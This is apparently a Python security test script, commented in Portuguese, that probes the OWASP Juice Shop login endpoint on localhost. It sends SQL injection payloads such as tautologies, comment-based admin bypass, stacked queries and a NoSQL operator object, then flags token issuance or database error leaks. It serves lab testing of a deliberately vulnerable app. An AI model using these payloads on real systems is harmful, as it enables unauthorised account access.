#!/usr/bin/env python3
"""
Verificação Defensiva de Controle de Segurança — PTES (SQL Injection Testing / Technical Guidelines)
Alvo: OWASP Juice Shop (http://localhost:3000/rest/user/login)
Objetivo: Sondagem ampla em fluxo único com entradas estruturalmente inválidas, caracteres
especiais, campos vazios e tipos inesperados no endpoint de login, reportando comportamentos
anômalos (bypass, erro 500, vazamento de stack trace/banco) versus rejeição controlada.
"""

import requests

BASE_URL = "http://localhost:3000"
LOGIN_ENDPOINT = f"{BASE_URL}/rest/user/login"
TIMEOUT = 10

LEAK_KEYWORDS = [
    "sqlite_error",
    "sequelizedatabaseerror",
    "syntax error",
    "stack",
    "select * from",
    "at ",
    "sql",
]

PROBE_INPUTS = [
    {"desc": "Credencial vazia", "payload": {"email": "", "password": ""}},
    {"desc": "Campos nulos (None)", "payload": {"email": None, "password": None}},
    {"desc": "Aspas simples isolada", "payload": {"email": "'", "password": "123"}},
    {"desc": "Aspas duplas e ponto-e-vírgula", "payload": {"email": "\";--", "password": "123"}},
    {"desc": "Comentário SQL com conta admin", "payload": {"email": "admin@juice-sh.op'--", "password": "qualquer"}},
    {"desc": "Expressão tautológica no email", "payload": {"email": "' OR 1=1--", "password": "123"}},
    {"desc": "Expressão tautológica na senha", "payload": {"email": "admin@juice-sh.op", "password": "' OR '1'='1"}},
    {"desc": "Múltiplas instruções com ponto e vírgula", "payload": {"email": "test'; SELECT 1;--", "password": "123"}},
    {"desc": "Comentário de bloco C-style", "payload": {"email": "admin@juice-sh.op'/**/OR/**/1=1--", "password": "123"}},
    {"desc": "Tipo numérico inesperado no email", "payload": {"email": 12345, "password": 67890}},
    {"desc": "Tipo lista/array no campo email", "payload": {"email": ["admin@juice-sh.op"], "password": "123"}},
    {"desc": "Objeto JSON aninhado (estilo NoSQL / operador)", "payload": {"email": {"$gt": ""}, "password": "123"}},
    {"desc": "String longa com caracteres especiais combinados", "payload": {"email": "'\"`\\;--/*()*/", "password": "'\"`"}},
]


def inspect_leaks(text: str) -> list[str]:
    lower = text.lower()
    return [kw for kw in LEAK_KEYWORDS if kw in lower]


def run_ptes_login_probe():
    print("=" * 78)
    print("SONDAGEM DE VALIDAÇÃO DE ENTRADA — PTES (Fluxo Único de Entradas Inválidas)")
    print(f"Endpoint: {LOGIN_ENDPOINT}")
    print("=" * 78)

    controlled = []
    anomalies = []

    for idx, probe in enumerate(PROBE_INPUTS, start=1):
        desc = probe["desc"]
        payload = probe["payload"]
        try:
            resp = requests.post(LOGIN_ENDPOINT, json=payload, timeout=TIMEOUT)
            status = resp.status_code
            body = resp.text
        except requests.RequestException as exc:
            anomalies.append((idx, desc, payload, f"Exceção de requisição: {exc}"))
            print(f"[{idx:02d}] {desc} -> ANOMALIA (Exceção: {exc})")
            continue

        leaks = inspect_leaks(body)

        if status == 200 and "authentication" in body.lower():
            reason = "HTTP 200 com token de autenticação emitido para entrada malformada (Bypass)"
            anomalies.append((idx, desc, payload, reason))
            print(f"[{idx:02d}] {desc} | Status: {status} -> ANÔMALO ({reason})")
        elif status >= 500 or leaks:
            reason = f"HTTP {status} com exposição de erro interno/banco (assinaturas: {leaks})"
            anomalies.append((idx, desc, payload, reason))
            print(f"[{idx:02d}] {desc} | Status: {status} -> ANÔMALO ({reason})")
        elif status in (400, 401, 403, 422):
            controlled.append((idx, desc, payload, f"HTTP {status} (rejeição limpa)"))
            print(f"[{idx:02d}] {desc} | Status: {status} -> ESPERADO (Rejeição controlada)")
        else:
            reason = f"Status HTTP inesperado: {status}"
            anomalies.append((idx, desc, payload, reason))
            print(f"[{idx:02d}] {desc} | Status: {status} -> ANÔMALO ({reason})")

    print("\n" + "=" * 78)
    print("RESUMO DA SONDAGEM PTES")
    print("=" * 78)
    print(f"Total de entradas enviadas : {len(PROBE_INPUTS)}")
    print(f"Rejeições controladas (OK) : {len(controlled)}")
    print(f"Comportamentos anômalos    : {len(anomalies)}")

    if anomalies:
        print("\nDetalhamento das entradas com comportamento anômalo:")
        for idx, desc, payload, reason in anomalies:
            print(f"  - [#{idx:02d}] {desc}")
            print(f"    Payload : {payload}")
            print(f"    Anomalia: {reason}")
    print("=" * 78)


if __name__ == "__main__":
    run_ptes_login_probe()
